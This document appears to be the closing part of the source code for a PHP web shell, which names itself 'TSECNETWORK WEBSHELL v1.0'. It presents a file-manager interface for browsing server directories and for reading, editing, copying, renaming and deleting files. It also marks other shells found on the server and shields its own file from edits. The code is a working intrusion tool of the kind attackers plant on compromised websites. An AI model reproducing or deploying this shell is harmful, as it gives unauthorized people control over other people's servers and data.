        <?php else: ?>
            <span class="dir-current"><?php echo htmlspecialchars($part); ?></span>
        <?php endif;
        endforeach; ?>
    </div>

    <!-- TABLE -->
    <div class="xp-table-wrap">
    <table id="fileTable">
    <thead>
    <tr>
        <th style="width:40%;">Name</th>
        <th style="width:10%;">Size</th>
        <th style="width:9%;">Perms</th>
        <th style="width:16%;">Modified</th>
        <th style="width:25%;">Actions</th>
    </tr>
    </thead>
    <tbody>
    <?php
    usort($items, function($a, $b) {
        if ($a['is_dir'] != $b['is_dir']) return $a['is_dir'] ? -1 : 1;
        return strcasecmp($a['name'], $b['name']);
    });

    foreach ($items as $item):
        $full_path = $current_dir . '/' . $item['name'];
        $url_name = urlencode($item['name']);
        $is_dir = $item['is_dir'];
        $is_suspicious = $item['is_suspicious'];
        $is_shell_self = $item['is_shell_self'];

        if ($is_dir) {
            $row_class = 'dir-row';
            $icon = '📁';
            $badge = '';
            $can_edit = false;
        } elseif ($is_shell_self) {
            $row_class = 'shell-self-row';
            $icon = '🔒';
            $badge = '<span class="badge badge-self">SELF</span>';
            $can_edit = false;
        } elseif ($is_suspicious) {
            $row_class = 'suspicious-row';
            $icon = '⚠️';
            $badge = '<span class="badge badge-shell">SHELL</span>';
            $can_edit = true;
        } else {
            $row_class = 'file-row';
            $icon = '📄';
            $badge = '';
            $can_edit = true;
        }

        $size_display = $is_dir ? '-' : ($item['size'] < 1024 ? $item['size'] . ' B' : ($item['size'] < 1048576 ? round($item['size']/1024,1) . ' KB' : round($item['size']/1048576,1) . ' MB'));
    ?>
    <tr class="<?php echo $row_class; ?>" data-name="<?php echo htmlspecialchars(strtolower($item['name'])); ?>">
        <td class="name-cell">
            <span class="icon-<?php echo $is_dir ? 'folder' : 'file'; ?>"><?php echo $icon; ?></span>
            <?php if ($is_dir): ?>
            <a href="?dir=<?php echo urlencode($full_path); ?>"><?php echo htmlspecialchars($item['name']); ?></a>
            <?php else: ?>
            <a href="#" onclick="<?php echo $can_edit ? "editFile('".addslashes($full_path)."')" : "alert('This is the shell itself. Cannot edit.');"; ?>;return false;"><?php echo htmlspecialchars($item['name']); ?></a>
            <?php echo $badge; ?>
            <?php endif; ?>
        </td>
        <td><?php echo $size_display; ?></td>
        <td><?php echo $item['perms']; ?></td>
        <td><?php echo $item['mtime']; ?></td>
        <td class="action-links">
            <?php if (!$is_dir): ?>
                <?php if ($can_edit): ?>
                <a href="#" onclick="editFile('<?php echo addslashes($full_path); ?>');return false;">✏ Edit</a>
                <?php else: ?>
                <span class="link-disabled">✏ Edit</span>
                <?php endif; ?>
            <?php endif; ?>
            <a href="#" onclick="copyItem('<?php echo addslashes($item['name']); ?>');return false;">📋 Copy</a>
            <a href="#" onclick="renameItem('<?php echo addslashes($item['name']); ?>');return false;">✎ Rename</a>
            <a href="?dir=<?php echo urlencode($current_dir); ?>&delete=<?php echo $url_name; ?>" class="link-delete" onclick="return confirm('Delete <?php echo addslashes($item['name']); ?>?')">🗑 Delete</a>
        </td>
    </tr>
    <?php endforeach; ?>
    </tbody>
    </table>
    </div>

    <!-- STATUS BAR -->
    <div class="xp-statusbar">
        <span class="s-cell">TSECNETWORK WEBSHELL v1.0</span>
        <span class="s-cell">Connected</span>
        <span class="s-cell"><?php echo count($items); ?> object(s)</span>
        <span class="s-cell" style="margin-left:auto;">User: <?php echo htmlspecialchars(@get_current_user() ?: 'n/a'); ?></span>
    </div>

</div>

<!-- EDIT MODAL -->
<div class="modal-overlay" id="editModal">
    <div class="modal">
        <div class="modal-title">
            <span><span class="t-icon">📝</span>Edit File — Notepad</span>
            <button class="t-btn" onclick="closeModal('editModal')">×</button>
        </div>
        <div class="modal-infobar">
            <span><span class="milabel">File:</span> <span class="mivalue" id="editFilenameDisplay"></span></span>
            <span><span class="milabel">Path:</span> <span class="mivalue" id="editPathDisplay"></span></span>
        </div>
        <form method="POST" id="editForm">
            <input type="hidden" name="filepath" id="editFilepath">
            <div class="modal-body">
                <textarea name="file_content" id="editContent" spellcheck="false" wrap="off"></textarea>
            </div>
            <div class="modal-footer">
                <span style="color:#666;font-size:10px;margin-right:auto;">Ctrl+Enter to save</span>
                <button type="button" class="btn" onclick="closeModal('editModal')">Cancel</button>
                <button type="submit" name="save_file" class="btn btn-green">💾 Save</button>
            </div>
        </form>
    </div>
</div>

<!-- COPY MODAL -->
<div class="modal-overlay" id="copyModal">
    <div class="modal" style="max-width:480px;">
        <div class="modal-title">
            <span><span class="t-icon">📋</span>Copy Item</span>
            <button class="t-btn" onclick="closeModal('copyModal')">×</button>
        </div>
        <form method="POST">
            <div class="modal-body">
                <div style="margin-bottom:6px;color:#666;">Source:</div>
                <input type="text" name="copy_src" id="copySrc" readonly style="width:100%;background:#f0f0f0;color:#666;">
                <div style="margin:10px 0 6px;color:#666;">Destination:</div>
                <input type="text" name="copy_dst" id="copyDst" placeholder="Enter destination path" style="width:100%;">
            </div>
            <div class="modal-footer">
                <button type="button" class="btn" onclick="closeModal('copyModal')">Cancel</button>
                <button type="submit" class="btn btn-blue">📋 Copy</button>
            </div>
        </form>
    </div>
</div>

<!-- RENAME MODAL -->
<div class="modal-overlay" id="renameModal">
    <div class="modal" style="max-width:480px;">
        <div class="modal-title">
            <span><span class="t-icon">✎</span>Rename Item</span>
            <button class="t-btn" onclick="closeModal('renameModal')">×</button>
        </div>
        <form method="POST">
            <div class="modal-body">
                <div style="margin-bottom:6px;color:#666;">Current name:</div>
                <input type="text" name="rename_old" id="renameOld" readonly style="width:100%;background:#f0f0f0;color:#666;">
                <div style="margin:10px 0 6px;color:#666;">New name:</div>
                <input type="text" name="rename_new" id="renameNew" placeholder="Enter new name" style="width:100%;">
            </div>
            <div class="modal-footer">
                <button type="button" class="btn" onclick="closeModal('renameModal')">Cancel</button>
                <button type="submit" class="btn btn-green">✎ Rename</button>
            </div>
        </form>
    </div>
</div>

<script>
function showModal(id) { document.getElementById(id).classList.add('active'); }
function closeModal(id) { document.getElementById(id).classList.remove('active'); }
document.querySelectorAll('.modal-overlay').forEach(el => {
    el.addEventListener('click', function(e) { if (e.target === this) this.classList.remove('active'); });
});
document.addEventListener('keydown', function(e) {
    if (e.key === 'Escape') {
        document.querySelectorAll('.modal-overlay.active').forEach(m => m.classList.remove('active'));
    }
    if ((e.ctrlKey || e.metaKey) && e.key === 'Enter') {
        var editForm = document.getElementById('editForm');
        if (editForm && document.getElementById('editModal').classList.contains('active')) {
            editForm.submit();
        }
    }
    if ((e.ctrlKey || e.metaKey) && e.key === 'f') {
        e.preventDefault();
        var inp = document.getElementById('searchInput');
        inp.focus();
        inp.select();
    }
});

function filterTable(query) {
    var q = query.toLowerCase().trim();
    var rows = document.querySelectorAll('#fileTable tbody tr');
    var visible = 0;
    rows.forEach(function(row) {
        var name = row.getAttribute('data-name') || '';
        if (q === '' || name.indexOf(q) !== -1) {
            row.classList.remove('hidden-row');
            visible++;
        } else {
            row.classList.add('hidden-row');
        }
    });
    document.getElementById('itemCount').textContent = visible + ' / <?php echo count($items); ?> objects';
}

document.getElementById('searchInput').addEventListener('keydown', function(e) {
    if (e.key === 'Escape') { this.value = ''; filterTable(''); this.blur(); }
});

function editFile(path) {
    var filename = path.split('/').pop();
    var shellSelf = '<?php echo $SHELL_SELF; ?>';
    if (filename === shellSelf) {
        alert('Cannot edit shell file itself (' + shellSelf + ')');
        return;
    }
    document.getElementById('editFilenameDisplay').textContent = filename;
    document.getElementById('editPathDisplay').textContent = path;
    document.getElementById('editFilepath').value = path;
    document.getElementById('editContent').value = 'Loading file content...';
    showModal('editModal');
    var xhr = new XMLHttpRequest();
    xhr.open('GET', '?ajax=read&file=' + encodeURIComponent(path), true);
    xhr.onload = function() {
        if (xhr.status === 200) {
            document.getElementById('editContent').value = xhr.responseText;
        } else {
            document.getElementById('editContent').value = '// Error reading file (HTTP ' + xhr.status + ')';
        }
    };
    xhr.onerror = function() {
        document.getElementById('editContent').value = '// Network error';
    };
    xhr.send();
}

function copyItem(name) {
    var currentDir = '<?php echo addslashes($current_dir); ?>';
    document.getElementById('copySrc').value = currentDir + '/' + name;
    document.getElementById('copyDst').value = '';
    setTimeout(function() { document.getElementById('copyDst').focus(); }, 150);
    showModal('copyModal');
}

function renameItem(name) {
    document.getElementById('renameOld').value = name;
    document.getElementById('renameNew').value = '';
    setTimeout(function() { document.getElementById('renameNew').focus(); }, 150);
    showModal('renameModal');
}
</script>

</body>
</html>
